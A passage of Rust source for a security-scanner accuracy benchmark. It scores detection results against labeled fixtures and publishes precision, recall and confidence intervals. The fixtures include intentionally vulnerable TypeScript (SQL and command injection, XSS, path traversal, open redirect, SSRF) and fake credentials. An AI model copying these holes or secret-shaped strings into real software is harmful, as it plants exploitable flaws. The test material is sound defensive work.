//! Labeled security-report accuracy benchmark & evaluator.
//!
//! Runs Otto's native zero-network detection pipeline (`verifier`, `secrets_scanner`,
//! `gha_scanner`, `iac_scanner`, `sca_graph` + deterministic advisory matcher, and
//! `consensus`) over a versioned, content-hashed labeled fixture collection spanning
//! all four core security categories (`SAST`, `SCA`, `Secrets`, `Misconfig`) and
//! multiple languages/ecosystems.
//!
//! Publishes:
//! - True-positive, false-positive, true-negative, and missed-case (`FN`) counts
//!   overall, per category, per language, and per `(category, language)`.
//! - Precision, recall, false-positive rate, F1, and 95% Wilson score confidence
//!   intervals.
//! - Explicit uncertainty warnings for sparse categories/languages
//!   (`n_pos < SPARSE_SAMPLE_THRESHOLD` or `n_neg < SPARSE_SAMPLE_THRESHOLD`).
//! - Exact fixture versions and SHA-256 content hashes for full traceability.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use tokio_util::sync::CancellationToken;

use crate::consensus::{canonical_cwe, cluster_and_deduplicate};
use crate::remediation_proof::version_is_at_least_fixed;
use crate::sca_graph::{enrich_sca_findings, LockfileEcosystem, LockfileGraph};
use crate::verifier::verify_sast_findings;
use crate::{gha_scanner, iac_scanner, secrets_scanner, Check, Finding, ScanSettings, Severity};

/// Version identifier of Otto's built-in labeled accuracy fixture collection.
pub const BUILTIN_COLLECTION_NAME: &str = "otto-security-labeled-corpus";
pub const BUILTIN_COLLECTION_VERSION: &str = "1.0.0";

/// Categories or languages with fewer than this many positive OR negative
/// labeled cases are flagged as sparse with an explicit uncertainty warning.
pub const SPARSE_SAMPLE_THRESHOLD: usize = 5;

/// High-level security reporting category evaluated by the accuracy suite.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AccuracyCategory {
    Sast,
    Sca,
    Secrets,
    Misconfig,
}

impl AccuracyCategory {
    pub const fn label(self) -> &'static str {
        match self {
            Self::Sast => "SAST",
            Self::Sca => "SCA",
            Self::Secrets => "Secrets",
            Self::Misconfig => "Misconfig",
        }
    }
}

/// Ground-truth polarity of one labeled test case.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CaseLabel {
    TruePositive,
    TrueNegative,
}

/// One ground-truth expectation inside a labeled fixture file.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ExpectedCase {
    pub case_id: String,
    pub label: CaseLabel,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub expected_cwe: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub expected_rule_prefix: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub expected_package: Option<String>,
}

/// One versioned fixture file in the labeled evaluation collection.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LabeledFixture {
    pub id: String,
    pub fixture_version: String,
    pub fixture_sha256: String,
    pub category: AccuracyCategory,
    pub language: String,
    pub rel_path: String,
    pub content: String,
    pub expected_cases: Vec<ExpectedCase>,
}

impl LabeledFixture {
    pub fn new(
        id: impl Into<String>,
        fixture_version: impl Into<String>,
        category: AccuracyCategory,
        language: impl Into<String>,
        rel_path: impl Into<String>,
        content: impl Into<String>,
        expected_cases: Vec<ExpectedCase>,
    ) -> Self {
        let content = content.into();
        let fixture_sha256 = hex::encode(Sha256::digest(content.as_bytes()));
        Self {
            id: id.into(),
            fixture_version: fixture_version.into(),
            fixture_sha256,
            category,
            language: language.into(),
            rel_path: rel_path.into(),
            content,
            expected_cases,
        }
    }

    pub fn version_tag(&self) -> String {
        let short = &self.fixture_sha256[..self.fixture_sha256.len().min(12)];
        format!("{}@{short}", self.fixture_version)
    }
}

/// Deterministic offline SCA advisory record used when evaluating labeled
/// lockfile fixtures without network calls.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LabeledScaAdvisory {
    pub ecosystem: String,
    pub package_name: String,
    pub fixed_version: String,
    pub cve_id: String,
    pub cwe_id: String,
}

/// A maintained, versioned, content-hashed collection of labeled fixtures.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LabeledFixtureCollection {
    pub name: String,
    pub version: String,
    pub collection_sha256: String,
    pub fixtures: Vec<LabeledFixture>,
    pub sca_advisories: Vec<LabeledScaAdvisory>,
}

impl LabeledFixtureCollection {
    pub fn build(
        name: impl Into<String>,
        version: impl Into<String>,
        mut fixtures: Vec<LabeledFixture>,
        sca_advisories: Vec<LabeledScaAdvisory>,
    ) -> Self {
        let name = name.into();
        let version = version.into();
        fixtures.sort_by(|a, b| a.id.cmp(&b.id));
        let mut hasher = Sha256::new();
        hasher.update(format!("{name}@{version}\0").as_bytes());
        for fx in &fixtures {
            hasher.update(
                format!(
                    "{}|{}|{}|{:?}|{}|{}|{}\n",
                    fx.id,
                    fx.fixture_version,
                    fx.fixture_sha256,
                    fx.category,
                    fx.language,
                    fx.rel_path,
                    fx.expected_cases.len()
                )
                .as_bytes(),
            );
            for case in &fx.expected_cases {
                hasher.update(
                    format!(
                        "  {}|{:?}|{:?}|{:?}|{:?}\n",
                        case.case_id,
                        case.label,
                        case.expected_cwe,
                        case.expected_rule_prefix,
                        case.expected_package
                    )
                    .as_bytes(),
                );
            }
        }
        let collection_sha256 = hex::encode(hasher.finalize());
        Self {
            name,
            version,
            collection_sha256,
            fixtures,
            sca_advisories,
        }
    }
}

/// 95% Wilson score confidence interval for a binomial proportion (`[0.0, 1.0]`).
#[derive(Debug, Clone, Copy, PartialEq, Serialize, Deserialize)]
pub struct ConfidenceInterval {
    pub lower: f64,
    pub upper: f64,
}

/// Accuracy counts, rates, 95% Wilson confidence intervals, fixture versions,
/// and sparse-sample uncertainty notice for one aggregation bucket.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct AccuracyMetrics {
    pub tp: usize,
    pub fp: usize,
    pub fn_missed: usize,
    pub tn: usize,
    pub positive_cases: usize,
    pub negative_cases: usize,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub precision: Option<f64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub recall: Option<f64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub false_positive_rate: Option<f64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub f1: Option<f64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub precision_ci95: Option<ConfidenceInterval>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub recall_ci95: Option<ConfidenceInterval>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub fpr_ci95: Option<ConfidenceInterval>,
    pub sparse: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub uncertainty_note: Option<String>,
    pub fixture_versions: BTreeMap<String, String>,
}

/// Metrics scoped to one `(category, language)` pair.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct CategoryLanguageMetrics {
    pub category: AccuracyCategory,
    pub language: String,
    pub metrics: AccuracyMetrics,
}

/// Manifest entry published with the accuracy report for fixture traceability.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct FixtureManifestEntry {
    pub id: String,
    pub fixture_version: String,
    pub fixture_sha256: String,
    pub category: AccuracyCategory,
    pub language: String,
    pub rel_path: String,
    pub tp_cases: usize,
    pub tn_cases: usize,
}

/// Traceable record of a single false positive or missed true-positive case.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RecordedMismatch {
    pub fixture_id: String,
    pub fixture_version: String,
    pub category: AccuracyCategory,
    pub language: String,
    pub rel_path: String,
    pub detail: String,
}

/// Complete published accuracy evaluation report.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct AccuracyReport {
    pub collection_name: String,
    pub collection_version: String,
    pub collection_sha256: String,
    pub generated_at: String,
    pub sparse_threshold: usize,
    pub overall: AccuracyMetrics,
    pub by_category: BTreeMap<AccuracyCategory, AccuracyMetrics>,
    pub by_language: BTreeMap<String, AccuracyMetrics>,
    pub by_category_and_language: Vec<CategoryLanguageMetrics>,
    pub fixture_manifest: Vec<FixtureManifestEntry>,
    pub false_positives: Vec<RecordedMismatch>,
    pub missed_cases: Vec<RecordedMismatch>,
}

/// Compute the 95% Wilson score confidence interval (`z = 1.959964`) for
/// `successes / trials`. Returns `None` when `trials == 0`.
pub fn wilson_ci95(successes: usize, trials: usize) -> Option<ConfidenceInterval> {
    if trials == 0 {
        return None;
    }
    let n = trials as f64;
    let p = (successes.min(trials) as f64) / n;
    let z = 1.959_963_984_540_054_f64;
    let z2 = z * z;
    let denom = 1.0 + z2 / n;
    let center = (p + z2 / (2.0 * n)) / denom;
    let margin = (z * ((p * (1.0 - p) + z2 / (4.0 * n)) / n).sqrt()) / denom;
    Some(ConfidenceInterval {
        lower: (center - margin).clamp(0.0, 1.0),
        upper: (center + margin).clamp(0.0, 1.0),
    })
}

#[derive(Default)]
struct BucketAccum {
    tp: usize,
    fp: usize,
    fn_missed: usize,
    tn: usize,
    fixture_versions: BTreeMap<String, String>,
}

impl BucketAccum {
    fn finish(self) -> AccuracyMetrics {
        let positive_cases = self.tp + self.fn_missed;
        let negative_cases = self.fp + self.tn;
        let precision = if self.tp + self.fp == 0 {
            None
        } else {
            Some(self.tp as f64 / (self.tp + self.fp) as f64)
        };
        let recall = if positive_cases == 0 {
            None
        } else {
            Some(self.tp as f64 / positive_cases as f64)
        };
        let false_positive_rate = if negative_cases == 0 {
            None
        } else {
            Some(self.fp as f64 / negative_cases as f64)
        };
        let f1 = match (precision, recall) {
            (Some(p), Some(r)) if p + r > 0.0 => Some(2.0 * p * r / (p + r)),
            (Some(_), Some(_)) => Some(0.0),
            _ => None,
        };
        let precision_ci95 = wilson_ci95(self.tp, self.tp + self.fp);
        let recall_ci95 = wilson_ci95(self.tp, positive_cases);
        let fpr_ci95 = wilson_ci95(self.fp, negative_cases);

        let sparse =
            positive_cases < SPARSE_SAMPLE_THRESHOLD || negative_cases < SPARSE_SAMPLE_THRESHOLD;
        let uncertainty_note = sparse.then(|| {
            let recall_span = recall_ci95
                .map(|ci| format!("recall 95% CI [{:.1}%, {:.1}%]", ci.lower * 100.0, ci.upper * 100.0))
                .unwrap_or_else(|| "recall CI unavailable".into());
            let fpr_span = fpr_ci95
                .map(|ci| format!("FPR 95% CI [{:.1}%, {:.1}%]", ci.lower * 100.0, ci.upper * 100.0))
                .unwrap_or_else(|| "FPR CI unavailable".into());
            format!(
                "Sparse sample (n_pos={positive_cases}, n_neg={negative_cases}, threshold={SPARSE_SAMPLE_THRESHOLD}): {recall_span}, {fpr_span}; treat point estimates as high-uncertainty."
            )
        });

        AccuracyMetrics {
            tp: self.tp,
            fp: self.fp,
            fn_missed: self.fn_missed,
            tn: self.tn,
            positive_cases,
            negative_cases,
            precision,
            recall,
            false_positive_rate,
            f1,
            precision_ci95,
            recall_ci95,
            fpr_ci95,
            sparse,
            uncertainty_note,
            fixture_versions: self.fixture_versions,
        }
    }
}

/// Evaluate Otto's built-in labeled fixture collection end-to-end across SAST,
/// SCA, Secrets, and Misconfig using Otto's native detection pipeline.
pub fn evaluate_builtin_collection() -> AccuracyReport {
    let collection = builtin_labeled_collection();
    evaluate_collection(&collection)
}

/// Materialize `collection` into a temporary workspace, run Otto's native
/// scanners against it, and score every labeled case.
pub fn evaluate_collection(collection: &LabeledFixtureCollection) -> AccuracyReport {
    let dir = tempfile::tempdir().expect("create accuracy evaluation tempdir");
    let root = dir.path();

    for fx in &collection.fixtures {
        let full = root.join(&fx.rel_path);
        if let Some(parent) = full.parent() {
            std::fs::create_dir_all(parent).expect("create fixture parent dir");
        }
        std::fs::write(&full, &fx.content).expect("write labeled fixture");
    }

    let settings = ScanSettings::default();
    let cancel = CancellationToken::new();
    let roots = vec![root.to_path_buf()];

    let mut findings: Vec<Finding> = Vec::new();
    let _ = verify_sast_findings(root, &mut findings, true);
    if let Ok((_, mut secret_findings)) =
        secrets_scanner::scan_roots_blocking(&roots, &settings, &cancel)
    {
        findings.append(&mut secret_findings);
    }
    if let Ok(Some((_, mut gha_findings))) =
        gha_scanner::scan_roots_blocking(&roots, &settings, &cancel)
    {
        findings.append(&mut gha_findings);
    }
    if let Ok(Some((_, mut iac_findings))) =
        iac_scanner::scan_roots_blocking(&roots, &settings, &cancel)
    {
        findings.append(&mut iac_findings);
    }

    // Deterministic offline SCA lockfile evaluation + real `sca_graph` enrichment.
    let mut sca_findings = evaluate_sca_fixtures(root, collection);
    let _ = enrich_sca_findings(&roots, &mut sca_findings);
    findings.append(&mut sca_findings);

    let _ = cluster_and_deduplicate(&mut findings);

    score_findings_against_collection(collection, &findings)
}

fn evaluate_sca_fixtures(root: &Path, collection: &LabeledFixtureCollection) -> Vec<Finding> {
    let mut out = Vec::new();
    for fx in &collection.fixtures {
        if fx.category != AccuracyCategory::Sca {
            continue;
        }
        let eco = match fx.language.as_str() {
            "npm" => LockfileEcosystem::Npm,
            "cargo" => LockfileEcosystem::Cargo,
            "pnpm" => LockfileEcosystem::Pnpm,
            "yarn" => LockfileEcosystem::Yarn,
            "go" => LockfileEcosystem::Go,
            "python" => LockfileEcosystem::Python,
            _ => continue,
        };
        let graph = match eco {
            LockfileEcosystem::Npm => {
                LockfileGraph::parse_package_lock_json(&fx.rel_path, &fx.content)
            }
            LockfileEcosystem::Cargo => LockfileGraph::parse_cargo_lock(&fx.rel_path, &fx.content),
            LockfileEcosystem::Pnpm => {
                LockfileGraph::parse_pnpm_lock_yaml(&fx.rel_path, &fx.content)
            }
            LockfileEcosystem::Yarn => LockfileGraph::parse_yarn_lock(&fx.rel_path, &fx.content),
            LockfileEcosystem::Go => {
                LockfileGraph::parse_go_mod_and_sum(&fx.rel_path, &fx.content, None)
            }
            LockfileEcosystem::Python => {
                LockfileGraph::parse_python_lockfile(&fx.rel_path, &fx.content)
            }
        };
        for adv in &collection.sca_advisories {
            if !adv.ecosystem.eq_ignore_ascii_case(&fx.language) {
                continue;
            }
            for copy in graph.packaged_copies(&adv.package_name, 4) {
                if !version_is_at_least_fixed(&copy.node.version, &adv.fixed_version) {
                    let fp_raw = format!(
                        "sca-eval\0{}\0{}\0{}\0{}",
                        fx.rel_path, adv.cve_id, copy.node.name, copy.node.version
                    );
                    out.push(Finding {
                        sarif_source: None,
                        fingerprint: hex::encode(Sha256::digest(fp_raw.as_bytes())),
                        engine: "otto-sca-eval".into(),
                        check: Check::Vulnerability,
                        severity: Severity::High,
                        root: root.to_string_lossy().into_owned(),
                        path: fx.rel_path.clone(),
                        line: copy.node.line,
                        end_line: copy.node.line,
                        rule: adv.cve_id.clone(),
                        title: format!("{} in {}", adv.cve_id, copy.node.name),
                        description: format!(
                            "{}@{} is below fixed version {}",
                            copy.node.name, copy.node.version, adv.fixed_version
                        ),
                        fix: format!("Upgrade {} to {}", copy.node.name, adv.fixed_version),
                        cve_ids: vec![adv.cve_id.clone()],
                        cwe_ids: vec![adv.cwe_id.clone()],
                        package_name: Some(copy.node.name.clone()),
                        installed_version: Some(copy.node.version.clone()),
                        fixed_version: Some(adv.fixed_version.clone()),
                        references: Vec::new(),
                        original_severity: None,
                        relevance: None,
                        mitigation_reason: None,
                        reachability: None,
                        suppressions: Vec::new(),
                    });
                }
            }
        }
    }
    out
}

/// Score an arbitrary set of `findings` against `collection` (useful both for
/// live native evaluation and deterministic synthetic FP/FN regression tests).
pub fn score_findings_against_collection(
    collection: &LabeledFixtureCollection,
    findings: &[Finding],
) -> AccuracyReport {
    let mut overall = BucketAccum::default();
    let mut by_category: BTreeMap<AccuracyCategory, BucketAccum> = BTreeMap::new();
    let mut by_language: BTreeMap<String, BucketAccum> = BTreeMap::new();
    let mut by_cat_lang: BTreeMap<(AccuracyCategory, String), BucketAccum> = BTreeMap::new();
    let mut fixture_manifest = Vec::with_capacity(collection.fixtures.len());
    let mut false_positives = Vec::new();
    let mut missed_cases = Vec::new();

    for fx in &collection.fixtures {
        let ver_tag = fx.version_tag();
        let fx_findings: Vec<&Finding> = findings
            .iter()
            .filter(|f| f.path == fx.rel_path && finding_matches_category(f, fx.category))
            .collect();

        let tp_cases_list: Vec<&ExpectedCase> = fx
            .expected_cases
            .iter()
            .filter(|c| c.label == CaseLabel::TruePositive)
            .collect();
        let tn_cases_list: Vec<&ExpectedCase> = fx
            .expected_cases
            .iter()
            .filter(|c| c.label == CaseLabel::TrueNegative)
            .collect();

        fixture_manifest.push(FixtureManifestEntry {
            id: fx.id.clone(),
            fixture_version: fx.fixture_version.clone(),
            fixture_sha256: fx.fixture_sha256.clone(),
            category: fx.category,
            language: fx.language.clone(),
            rel_path: fx.rel_path.clone(),
            tp_cases: tp_cases_list.len(),
            tn_cases: tn_cases_list.len(),
        });

        let mut fx_tp = 0usize;
        let mut fx_fn = 0usize;
        let mut fx_fp = 0usize;
        let mut fx_tn = 0usize;

        for exp in &tp_cases_list {
            let matched = fx_findings.iter().any(|f| finding_matches_case(f, exp));
            if matched {
                fx_tp += 1;
            } else {
                fx_fn += 1;
                missed_cases.push(RecordedMismatch {
                    fixture_id: fx.id.clone(),
                    fixture_version: ver_tag.clone(),
                    category: fx.category,
                    language: fx.language.clone(),
                    rel_path: fx.rel_path.clone(),
                    detail: format!(
                        "Missed expected TP '{}' (cwe={:?}, pkg={:?}, rule_prefix={:?})",
                        exp.case_id,
                        exp.expected_cwe,
                        exp.expected_package,
                        exp.expected_rule_prefix
                    ),
                });
            }
        }

        if tp_cases_list.is_empty() && !tn_cases_list.is_empty() {
            // Pure TN fixture: any finding emitted on this fixture is a false positive;
            // each TN case with zero false positives counts cleanly toward TN.
            if fx_findings.is_empty() {
                fx_tn += tn_cases_list.len();
            } else {
                for f in &fx_findings {
                    fx_fp += 1;
                    false_positives.push(RecordedMismatch {
                        fixture_id: fx.id.clone(),
                        fixture_version: ver_tag.clone(),
                        category: fx.category,
                        language: fx.language.clone(),
                        rel_path: fx.rel_path.clone(),
                        detail: format!(
                            "False positive rule='{}' engine='{}' line={:?}",
                            f.rule, f.engine, f.line
                        ),
                    });
                }
                // Count remaining unaffected TN cases if there were fewer FPs than TN cases.
                fx_tn += tn_cases_list.len().saturating_sub(fx_findings.len());
            }
        } else if !tn_cases_list.is_empty() {
            // Mixed fixture: check whether any finding matches a TN case's rule/CWE/package.
            for exp in &tn_cases_list {
                let fp_hits: Vec<&&Finding> = fx_findings
                    .iter()
                    .filter(|f| finding_matches_case(f, exp))
                    .collect();
                if fp_hits.is_empty() {
                    fx_tn += 1;
                } else {
                    for f in fp_hits {
                        fx_fp += 1;
                        false_positives.push(RecordedMismatch {
                            fixture_id: fx.id.clone(),
                            fixture_version: ver_tag.clone(),
                            category: fx.category,
                            language: fx.language.clone(),
                            rel_path: fx.rel_path.clone(),
                            detail: format!(
                                "False positive on TN '{}' rule='{}' line={:?}",
                                exp.case_id, f.rule, f.line
                            ),
                        });
                    }
                }
            }
        }

        let add_to = |bucket: &mut BucketAccum| {
            bucket.tp += fx_tp;
            bucket.fp += fx_fp;
            bucket.fn_missed += fx_fn;
            bucket.tn += fx_tn;
            bucket
                .fixture_versions
                .insert(fx.id.clone(), ver_tag.clone());
        };
        add_to(&mut overall);
        add_to(by_category.entry(fx.category).or_default());
        add_to(by_language.entry(fx.language.clone()).or_default());
        add_to(
            by_cat_lang
                .entry((fx.category, fx.language.clone()))
                .or_default(),
        );
    }

    let by_category_done = by_category
        .into_iter()
        .map(|(k, v)| (k, v.finish()))
        .collect();
    let by_language_done = by_language
        .into_iter()
        .map(|(k, v)| (k, v.finish()))
        .collect();
    let by_category_and_language = by_cat_lang
        .into_iter()
        .map(|((category, language), acc)| CategoryLanguageMetrics {
            category,
            language,
            metrics: acc.finish(),
        })
        .collect();

    AccuracyReport {
        collection_name: collection.name.clone(),
        collection_version: collection.version.clone(),
        collection_sha256: collection.collection_sha256.clone(),
        generated_at: crate::store::now(),
        sparse_threshold: SPARSE_SAMPLE_THRESHOLD,
        overall: overall.finish(),
        by_category: by_category_done,
        by_language: by_language_done,
        by_category_and_language,
        fixture_manifest,
        false_positives,
        missed_cases,
    }
}

fn finding_matches_category(f: &Finding, category: AccuracyCategory) -> bool {
    match category {
        AccuracyCategory::Sast => f.check == Check::Sast,
        AccuracyCategory::Sca => f.check == Check::Vulnerability,
        AccuracyCategory::Secrets => f.check == Check::Secret,
        AccuracyCategory::Misconfig => {
            matches!(
                f.check,
                Check::Misconfiguration | Check::Sast | Check::Secret
            )
        }
    }
}

fn finding_matches_case(f: &Finding, exp: &ExpectedCase) -> bool {
    if let Some(ref want_cwe) = exp.expected_cwe {
        let want = canonical_cwe(want_cwe);
        if !f.cwe_ids.iter().any(|c| canonical_cwe(c) == want) {
            return false;
        }
    }
    if let Some(ref prefix) = exp.expected_rule_prefix {
        if !f.rule.starts_with(prefix) {
            return false;
        }
    }
    if let Some(ref pkg) = exp.expected_package {
        if !f
            .package_name
            .as_deref()
            .is_some_and(|p| p.eq_ignore_ascii_case(pkg))
        {
            return false;
        }
    }
    true
}

/// Publish a human-readable Markdown report showing precision, recall, FP rate,
/// false-positive and missed-case counts per category and per language, with
/// fixture versions and explicit uncertainty for sparse categories.
pub fn render_accuracy_markdown(report: &AccuracyReport) -> String {
    let fmt_pct = |v: Option<f64>| match v {
        Some(n) => format!("{:.1}%", n * 100.0),
        None => "N/A".into(),
    };
    let fmt_ci = |ci: Option<ConfidenceInterval>| match ci {
        Some(c) => format!("[{:.1}%, {:.1}%]", c.lower * 100.0, c.upper * 100.0),
        None => "—".into(),
    };

    let mut md = String::with_capacity(4096);
    md.push_str(&format!(
        "# Security Report Accuracy — {} v{}\n\n",
        report.collection_name, report.collection_version
    ));
    md.push_str(&format!(
        "- **Collection digest:** `{}`\n- **Sparse sample threshold:** {} positive / {} negative cases\n- **Overall:** TP={}, FP={}, Missed={}, TN={}, Precision={}, Recall={}, FP Rate={}\n\n",
        &report.collection_sha256[..16],
        report.sparse_threshold,
        report.sparse_threshold,
        report.overall.tp,
        report.overall.fp,
        report.overall.fn_missed,
        report.overall.tn,
        fmt_pct(report.overall.precision),
        fmt_pct(report.overall.recall),
        fmt_pct(report.overall.false_positive_rate),
    ));

    md.push_str("## Accuracy by Category\n\n");
    md.push_str("| Category | TP | FP | Missed | TN | Precision | Recall (95% CI) | FP Rate (95% CI) | Sparse / Uncertainty |\n");
    md.push_str("|---|---:|---:|---:|---:|---:|---|---|---|\n");
    for (cat, m) in &report.by_category {
        let unc = m.uncertainty_note.as_deref().unwrap_or("Sufficient sample");
        md.push_str(&format!(
            "| {} | {} | {} | {} | {} | {} | {} {} | {} {} | {} |\n",
            cat.label(),
            m.tp,
            m.fp,
            m.fn_missed,
            m.tn,
            fmt_pct(m.precision),
            fmt_pct(m.recall),
            fmt_ci(m.recall_ci95),
            fmt_pct(m.false_positive_rate),
            fmt_ci(m.fpr_ci95),
            unc,
        ));
    }
    md.push('\n');

    md.push_str("## False Positives & Missed Cases by Language\n\n");
    md.push_str("| Language | TP | FP | Missed | TN | Precision | Recall | FP Rate | Fixture Versions | Uncertainty |\n");
    md.push_str("|---|---:|---:|---:|---:|---:|---:|---:|---|---|\n");
    for (lang, m) in &report.by_language {
        let versions: Vec<String> = m
            .fixture_versions
            .iter()
            .map(|(id, ver)| format!("{id}={ver}"))
            .collect();
        let unc = if m.sparse {
            m.uncertainty_note.as_deref().unwrap_or("Sparse")
        } else {
            "Stable"
        };
        md.push_str(&format!(
            "| `{}` | {} | {} | {} | {} | {} | {} | {} | `{}` | {} |\n",
            lang,
            m.tp,
            m.fp,
            m.fn_missed,
            m.tn,
            fmt_pct(m.precision),
            fmt_pct(m.recall),
            fmt_pct(m.false_positive_rate),
            versions.join(", "),
            unc,
        ));
    }
    md.push('\n');

    if !report.false_positives.is_empty() {
        md.push_str("## Recorded False Positives\n\n");
        for fp in &report.false_positives {
            md.push_str(&format!(
                "- `{}` (`{}` / {} / `{}`): {}\n",
                fp.fixture_id, fp.fixture_version, fp.language, fp.rel_path, fp.detail
            ));
        }
        md.push('\n');
    }
    if !report.missed_cases.is_empty() {
        md.push_str("## Recorded Missed Cases\n\n");
        for fn_case in &report.missed_cases {
            md.push_str(&format!(
                "- `{}` (`{}` / {} / `{}`): {}\n",
                fn_case.fixture_id,
                fn_case.fixture_version,
                fn_case.language,
                fn_case.rel_path,
                fn_case.detail
            ));
        }
        md.push('\n');
    }

    md
}

/// Paths of the published accuracy evaluation artifacts written to disk.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct AccuracyArtifactPaths {
    pub markdown_path: PathBuf,
    pub json_path: PathBuf,
    pub report: AccuracyReport,
}

/// Repeatable accuracy reporting entry point (OT-18.03): evaluates the
/// versioned built-in labeled fixture collection across SAST, SCA, Secrets, and
/// Misconfig, and writes deterministic Markdown and JSON artifacts to
/// `output_dir`.
pub fn write_accuracy_artifacts(output_dir: &Path) -> std::io::Result<AccuracyArtifactPaths> {
    std::fs::create_dir_all(output_dir)?;
    let report = evaluate_builtin_collection();
    let md = render_accuracy_markdown(&report);
    let js = render_accuracy_json(&report);
    let markdown_path = output_dir.join("accuracy-report.md");
    let json_path = output_dir.join("accuracy-report.json");
    std::fs::write(&markdown_path, md)?;
    let pretty_json = serde_json::to_string_pretty(&js).map_err(std::io::Error::other)?;
    std::fs::write(&json_path, format!("{pretty_json}\n"))?;
    Ok(AccuracyArtifactPaths {
        markdown_path,
        json_path,
        report,
    })
}

/// Render structured JSON accuracy report (`otto-security-accuracy-report/v1`).
pub fn render_accuracy_json(report: &AccuracyReport) -> Value {
    json!({
        "format": "otto-security-accuracy-report/v1",
        "report": report,
    })
}

/// Build Otto's maintained, versioned labeled fixture collection covering
/// SAST (TypeScript, Python, Go, Rust), SCA (npm, Cargo), Secrets (env), and
/// Misconfig (GitHub Actions, Dockerfile, Terraform).
pub fn builtin_labeled_collection() -> LabeledFixtureCollection {
    let tp = |case_id: &str, cwe: Option<&str>, rule_prefix: Option<&str>, pkg: Option<&str>| {
        ExpectedCase {
            case_id: case_id.into(),
            label: CaseLabel::TruePositive,
            expected_cwe: cwe.map(str::to_owned),
            expected_rule_prefix: rule_prefix.map(str::to_owned),
            expected_package: pkg.map(str::to_owned),
        }
    };
    let tn = |case_id: &str| ExpectedCase {
        case_id: case_id.into(),
        label: CaseLabel::TrueNegative,
        expected_cwe: None,
        expected_rule_prefix: None,
        expected_package: None,
    };

    let secrets_vuln = format!(
        "AWS_ACCESS_KEY_ID={}7X9K2M4P8Q3R5T1W\nSTRIPE_KEY={}live_9aB3cD5eF7gH9iJ1kL3mN5oP\nDATABASE_URL=postgres://admin:S3cur3Pr0dPass99!@prod-db.internal:5432/app\n-----BEGIN {}-----\nMIIEpAIBAAKCAQEA7VZn6v2k9q3xLmNpQrStUvWxYz\n-----END {}-----\n",
        "AKIA", "sk_", "RSA PRIVATE KEY", "RSA PRIVATE KEY"
    );
    let secrets_safe = format!(
        "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\nDATABASE_URL=postgres://user:${{DB_PASSWORD}}@localhost:5432/app\nAPI_KEY=your_api_key_placeholder\n-----BEGIN {}-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA\n-----END {}-----\n",
        "PUBLIC KEY", "PUBLIC KEY"
    );

    let fixtures = vec![
        // ---------------- SAST: TypeScript (non-sparse: 6 TP, 5 TN) ----------------
        LabeledFixture::new(
            "sast-ts-vuln",
            "1.0.0",
            AccuracyCategory::Sast,
            "typescript",
            "src/ts_vulns.ts",
            r#"import express from "express";
import { exec } from "child_process";
import fs from "fs";
import axios from "axios";

export function sqli(req: any, db: any) {
    const id = req.query.id;
    return db.query("SELECT * FROM users WHERE id = " + id);
}

export function cmdi(req: any) {
    const host = req.query.host;
    return exec("ping -c 1 " + host);
}

export function xss(req: any, res: any) {
    const q = req.query.q;
    res.send("<h1>" + q + "</h1>");
}

export function pathTraversal(req: any) {
    const f = req.query.file;
    return fs.readFileSync(f, "utf8");
}

export function openRedirect(req: any, res: any) {
    const next = req.query.next;
    res.redirect(next);
}

export async function ssrf(req: any) {
    const target = req.query.url;
    return await axios.get(target);
}
"#,
            vec![
                tp("ts-sqli", Some("CWE-89"), None, None),
                tp("ts-cmdi", Some("CWE-78"), None, None),
                tp("ts-xss", Some("CWE-79"), None, None),
                tp("ts-path", Some("CWE-22"), None, None),
                tp("ts-redirect", Some("CWE-601"), None, None),
                tp("ts-ssrf", Some("CWE-918"), None, None),
            ],
        ),
        LabeledFixture::new(
            "sast-ts-safe",
            "1.0.0",
            AccuracyCategory::Sast,
            "typescript",
            "src/ts_safe.ts",
            r#"import fs from "fs";
import path from "path";
import axios from "axios";
import DOMPurify from "dompurify";

const ALLOWED_REDIRECTS = ["/home", "/dashboard"];
const ALLOWED_HOSTS = ["api.example.com"];

export function safeSql(req: any, db: any) {
    const id = req.query.id;
    return db.query("SELECT * FROM users WHERE id = $1", [id]);
}

export function safeXss(req: any, res: any) {
    const clean = DOMPurify.sanitize(req.query.q);
    res.send(clean);
}

export function safePath(req: any) {
    const resolved = path.resolve("/var/uploads", req.query.file);
    if (!resolved.startsWith("/var/uploads/")) {
        return null;
    }
    return fs.readFileSync(resolved, "utf8");
}

export function safeRedirect(req: any, res: any) {
    const next = req.query.next;
    if (ALLOWED_REDIRECTS.includes(next)) {
        res.redirect(next);
    }
}

export async function safeSsrf(req: any) {
    const raw = req.query.url;
    const parsed = new URL(raw);
    if (!ALLOWED_HOSTS.includes(parsed.hostname)) {
        return null;
    }
